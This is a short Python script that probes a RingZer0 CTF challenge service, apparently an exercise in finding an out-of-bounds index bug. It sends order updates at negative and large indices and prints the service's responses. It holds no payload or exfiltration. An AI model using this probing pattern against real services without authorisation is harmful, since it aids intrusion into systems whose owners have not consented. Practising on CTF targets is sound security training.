#!/usr/bin/env python3
import socket
import time

HOST = "challenges.ringzer0ctf.com"
PORT = 10235


def recv_until(sock, marker, timeout=4.0):
    sock.setblocking(False)
    out = b""
    end = time.time() + timeout
    while time.time() < end and marker not in out:
        try:
            d = sock.recv(65536)
            if not d:
                return out + b"[EOF]"
            out += d
        except BlockingIOError:
            time.sleep(0.005)
    sock.setblocking(True)
    return out


def update(sock, idx, val):
    sock.sendall(b"3\n")
    a = recv_until(sock, b"Order ID:")
    sock.sendall(str(idx).encode() + b"\n")
    b = recv_until(sock, b"Order information:")
    sock.sendall(val + b"\n")
    c = recv_until(sock, b"Your option:")
    return a + b + c


for idx in [0, -1, 1, 2, 10, 50, 61, 62, 63, 64, 65, 80, 100, 128, 256, 512, 1024]:
    with socket.create_connection((HOST, PORT), timeout=5) as s:
        recv_until(s, b"Your option:")
        out = update(s, idx, f"SPARSE{idx}".encode())
        s.sendall(b"1\n")
        view = recv_until(s, b"Your option:", 6.0)
        print(f"idx={idx} upd_prompt={b'Your option:' in out} eof={b'[EOF]' in out or b'[EOF]' in view} view_prompt={b'Your option:' in view} orders={view.count(b'Order no:')} bytes={len(view)}")
        print(view[:300].decode("latin1", "replace").replace("\n", "\\n"))
